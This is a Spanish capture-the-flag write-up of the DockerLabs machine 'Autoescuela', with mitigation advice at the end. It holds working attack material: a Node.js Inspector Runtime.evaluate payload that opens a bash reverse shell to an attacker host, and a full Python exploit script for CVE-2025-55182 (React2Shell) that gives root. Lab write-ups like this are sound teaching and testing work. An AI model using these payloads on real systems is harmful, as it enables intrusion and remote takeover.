- **Plataforma:** DockerLabs
- **Dificultad:** Fácil
- **SOG / Categoría:** Web / Node.js Inspector RCE / Privilege Escalation (CVE-2025-55182)
- **Fecha:** 2026-12-13

---

## 1. Resumen Ejecutivo

**Autoescuela** es una máquina Linux de dificultad fácil en DockerLabs que combina una mala configuración de depuración en Node.js con una vulnerabilidad crítica de deserialización en React Server Components. Durante el reconocimiento se identifica el servicio web principal en el puerto `8080` junto con el depurador V8 (*Node.js Inspector*) expuesto sin autenticación en `0.0.0.0:9229`, lo que permite ejecutar código JavaScript arbitrario vía WebSockets y obtener una *reverse shell* como `webuser`. En la fase de enumeración interna se detecta una aplicación Next.js (`15.0.0-rc.1`) ejecutándose bajo `root` en la interfaz interna `127.0.0.1:3000`, vulnerable a **CVE-2025-55182 (*React2Shell*)**, logrando Ejecución Remota de Comandos (RCE) con máximos privilegios para capturar la bandera final.

---

## 2. Reconocimiento

### Escaneo de Puertos

Barrido inicial de todos los puertos TCP activos y enumeración de versiones y scripts por defecto:

```bash
nmap -p- --open -sS --min-rate 5000 -n -Pn 172.17.0.2 -oN nmap_ports
nmap -sCV -p8080,9229 172.17.0.2 -oN nmap_services
```

**Puertos abiertos detectados:**

- `8080/tcp`: Servidor web Node.js / Express (*Autoescuela Hackcar*).
- `9229/tcp`: Interfaz de depuración V8 (*Node.js Inspector*) expuesta sin autenticación.

![Escaneo de puertos con Nmap](_adjuntos/DockerLabs-Autoescuela-NmapPuertos.png)

![Enumeración de servicios con Nmap](_adjuntos/DockerLabs-Autoescuela-NmapServicios.png)

### Enumeración Web

Inspección de rutas web en el puerto `8080` y extracción de metadatos de depuración en el puerto `9229`:

```bash
# Enumeración de rutas web en el puerto 8080
gobuster dir -u http://172.17.0.2:8080/ -w /usr/share/wordlists/dirb/common.txt -x php,html,txt -t 40

# Consulta del endpoint JSON del depurador de Node.js en el puerto 9229
curl -s http://172.17.0.2:9229/json
```

- En el puerto `8080` aparecieron las rutas `/`, `/carnets`, `/contacto` y `/css/` sin vectores directos en el código de la aplicación (`app.js`).
- En `9229/json` se obtuvo la `webSocketDebuggerUrl` (`ws://172.17.0.2:9229/2adcfaff-09a2-4bd0-a7be-22d19fbf35f3`) y la ruta del proceso principal (`/home/webuser/node_app/app.js`).

![](_adjuntos/DockerLabs-Autoescuela-Gobuster.png)

![](_adjuntos/DockerLabs-Autoescuela-CurlJson.png)

---

## 3. Explotación

### Vulnerabilidad Identificada

Exposición de la interfaz de depuración de Node.js (`--inspect=0.0.0.0:9229`) en todas las interfaces de red sin control de acceso. Cualquier cliente capaz de alcanzar el puerto puede conectarse mediante WebSockets al *Chrome DevTools Protocol* y evaluar código JavaScript arbitrario (`Runtime.evaluate`) con los privilegios del usuario que ejecuta el proceso (`webuser`).

### Ejecución del Exploit

1. **Oyente en Kali y conexión vía `wscat`:**

```bash
# Terminal 1 (Kali - oyente para reverse shell)
nc -nlvp 4444

# Terminal 2 (Kali - conexión al WebSocket del depurador)
wscat -c ws://172.17.0.2:9229/2adcfaff-09a2-4bd0-a7be-22d19fbf35f3
```

2. **Validación de RCE y lanzamiento de *reverse shell* (dentro de `wscat`):**

```json
{"id": 1, "method": "Runtime.evaluate", "params": {"expression": "process.mainModule.require('child_process').execSync('id').toString()"}}
```

Tras confirmar la ejecución como `uid=1001(webuser)`, se envía el *payload* de conexión inversa invocando `bash -c`:

```json
{"id": 1, "method": "Runtime.evaluate", "params": {"expression": "process.mainModule.require('child_process').execSync('bash -c \"bash -i >& /dev/tcp/172.17.0.1/4444 0>&1\"')"}}
```

![Recepción de reverse shell como webuser](_adjuntos/DockerLabs-Autoescuela-AccesoALaVictima.png)

3. **Estabilización completa de la TTY (dentro de la *shell* recibida en `netcat`):**

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Pulsar Ctrl + Z en teclado y ejecutar en Kali:
stty raw -echo; fg
# Pulsar Enter dos veces y ajustar entorno en la víctima:
export TERM=xterm
stty rows 40 columns 160
tty
```

4. **Lectura de la flag de usuario:**

```bash
cd /home/webuser && cat user.txt
# Resultado: DL{g2QrDUvg3HiqaWeZBbZa}
```

![Captura de la flag de usuario](_adjuntos/DockerLabs-Autoescuela-FlagUser.png)

---

## 4. Escalada de Privilegios

### Enumeración Interna

Comandos ejecutados dentro de la máquina para auditar privilegios locales, procesos activos y servicios internos:

```bash
# 1. Triaje estándar de privilegios (todos descartados)
id
sudo -l
find / -perm -4000 2>/dev/null
getcap -r / 2>/dev/null

# 2. Revisión de ficheros de la aplicación web, procesos, puertos internos y cron
ls -la / /home/webuser /home/webuser/node_app
cat /home/webuser/node_app/app.js
ps aux
netstat -tulpn
cat /etc/cron.d/e2scrub_all

# 3. Lectura del script de arranque del contenedor e inspección del servicio interno
cat /entrypoint.sh
curl -i -s http://127.0.0.1:3000/
```

![Enumeración interna inicial](_adjuntos/DockerLabs-Autoescuela-EnumeracionInterna1.png)

### Análisis del Servicio Interno (`127.0.0.1:3000`)

1. **Proceso corriendo como `root`:** `next-server (v15.0.0-rc.1)`, versión afectada por **CVE-2025-55182 (*React2Shell*)**, una vulnerabilidad de Ejecución Remota de Comandos previa a la autenticación en el deserializador del protocolo *Flight* de React Server Components.
2. **Binding interno:** La aplicación escucha exclusivamente en `127.0.0.1:3000`, por lo que no era visible desde el exterior en el escaneo inicial de Nmap.
3. **Confirmación en `/entrypoint.sh`:** El script de arranque levanta la aplicación Node.js pública bajo `webuser` y la aplicación interna Next.js bajo `root`. Al compartir ambos procesos el mismo *namespace* de red dentro del contenedor, la interfaz de *loopback* (`127.0.0.1:3000`) es accesible directamente desde la sesión de `webuser` sin necesidad de redirección de puertos.

![Procesos activos mostrando next-server como root](_adjuntos/DockerLabs-Autoescuela-PsAux.png)

![Contenido de /entrypoint.sh](_adjuntos/DockerLabs-Autoescuela-Entrypoint.sh.png)

### Explotación de CVE-2025-55182 como `root`

**Mecánica del exploit:** El deserializador *Flight* de React Server Components resuelve referencias de propiedades sin validar la cadena de prototipos. El *payload* inyecta un *chunk* malformado que:

1. Referencia `$1:__proto__:then` (*prototype pollution*).
2. Utiliza un objeto *Blob* falso (`$B1337`) como gancho de ejecución.
3. Resuelve `_formData.get` mediante `$1:constructor:constructor` apuntando al constructor global `Function`.
4. Evalúa `new Function("<código JS>")` invocando `child_process.execSync()` bajo los privilegios del proceso servidor (`root`).

**Nota técnica sobre el transporte HTTP:** El protocolo `multipart/form-data` exige terminadores de línea CRLF (`\r\n`). Enviar el cuerpo con `curl` y *heredoc* (LF) provoca que el *parser* ignore los campos; construir la petición con `http.client` en Python garantiza los bytes exactos y los tres campos *multipart* requeridos (`0`, `1` con `"$@0"` y `2` con `[]` referenciado por `"_chunks":"$Q2"`).

**Script de explotación (creado en Kali y transferido en Base64 a `/tmp/.x` en la víctima):**

```python
#!/usr/bin/env python3
# CVE-2025-55182 (React2Shell) - RCE local contra 127.0.0.1:3000
import http.client, sys

cmd = sys.argv[1] if len(sys.argv) > 1 else "id"
js = ("process.mainModule.require('child_process')"
      f".execSync('{cmd} >/tmp/.o 2>&1;chmod 644 /tmp/.o');")

boundary = "----WebKitFormBoundaryx8jO2oVc6SWP3Sad"

part0 = (
    '{"then":"$1:__proto__:then","status":"resolved_model","reason":-1,'
    '"value":"{\\"then\\":\\"$B1337\\"}",'
    '"_response":{"_prefix":"' + js.replace('"', '\\"') + '",'
    '"_chunks":"$Q2","_formData":{"get":"$1:constructor:constructor"}}}'
)

parts = []
parts.append(f'--{boundary}\r\nContent-Disposition: form-data; name="0"\r\n\r\n{part0}\r\n')
parts.append(f'--{boundary}\r\nContent-Disposition: form-data; name="1"\r\n\r\n"$@0"\r\n')
parts.append(f'--{boundary}\r\nContent-Disposition: form-data; name="2"\r\n\r\n[]\r\n')
body = "".join(parts) + f"--{boundary}--\r\n"

conn = http.client.HTTPConnection("127.0.0.1", 3000, timeout=15)
conn.request("POST", "/", body=body, headers={
    "Next-Action": "x",
    "Content-Type": f"multipart/form-data; boundary={boundary}",
})
r = conn.getresponse()
print("Status:", r.status)
print(r.read(3000).decode(errors="replace"))
```

**Transferencia y validación de ejecución como `root`:**

```bash
# En Kali:
base64 -w0 /tmp/.x > /tmp/.x.b64 && cat /tmp/.x.b64

# En la víctima (shell webuser):
echo "<BASE64>" | base64 -d > /tmp/.x
python3 /tmp/.x "id; hostname; ls -la /root"
cat /tmp/.o
```

La respuesta HTTP devuelve el `digest` confirmando `uid=0(root)` y `/tmp/.o` muestra el contenido de `/root`, donde reside `root.txt` (`-r--------`, 25 bytes).

![Ejecución del exploit CVE-2025-55182 como root](_adjuntos/DockerLabs-Autoescuela-EjecucionScript.png)

### Captura de la Flag de `root`

```bash
python3 /tmp/.x "cat /root/root.txt"
cat /tmp/.o
# Resultado: DL{Z8Gc5NFYMrH3W4vv5ZWa}
```

![Captura de la flag de root](_adjuntos/DockerLabs-Autoescuela-FlagRoot.png)

### Cierre y Limpieza de Artefactos

```bash
# En la víctima:
rm -f /tmp/.x /tmp/.o

# En Kali:
rm -f /tmp/.x /tmp/.x.b64
```

### Síntesis del Vector de Ataque

| # | Fase | Técnica | Resultado |
| :--- | :--- | :--- | :--- |
| 1 | Acceso inicial | Inspector de Node expuesto (`0.0.0.0:9229`) → `Runtime.evaluate` | Shell como `webuser` (`uid=1001`) |
| 2 | Enumeración | `ps aux`, `netstat -tulpn`, `/entrypoint.sh` | Next.js `15.0.0-rc.1` como `root` en `127.0.0.1:3000` |
| 3 | Pivote | Loopback alcanzable dentro del mismo *namespace* de red | Acceso HTTP al servicio interno |
| 4 | Escalada | CVE-2025-55182 (*React2Shell*) — deserialización *Flight* insegura | RCE como `root` (`uid=0`) |
| 5 | Objetivo | Lectura de `/root/root.txt` | Captura de flag final |

---

## 5. Conclusión y Mitigación

- **Fallo principal:** Exposición sin autenticación ni restricción de red del puerto de depuración V8 de Node.js (`--inspect=0.0.0.0:9229`) en producción, combinada con la ejecución de una versión preliminar y vulnerable de Next.js (`15.0.0-rc.1`, afectada por CVE-2025-55182) bajo privilegios de `root`.
- **Medidas correctivas:**
  1. **Deshabilitar el depurador en entornos productivos:** Eliminar la bandera `--inspect` al iniciar Node.js o, en caso de depuración puntual, vincularlo exclusivamente a `127.0.0.1` detrás de un túnel cifrado con autenticación.
  2. **Actualizar Next.js y React a versiones parcheadas:** Migrar a una rama estable de Next.js con la corrección oficial de **CVE-2025-55182** que valide la resolución de propiedades en el deserializador *Flight*.
  3. **Aplicar el Principio de Menor Privilegio (PoLP):** Ejecutar todos los servicios de aplicación (incluido el servidor interno de Next.js) bajo usuarios dedicados sin privilegios (`uid != 0`), nunca como `root`.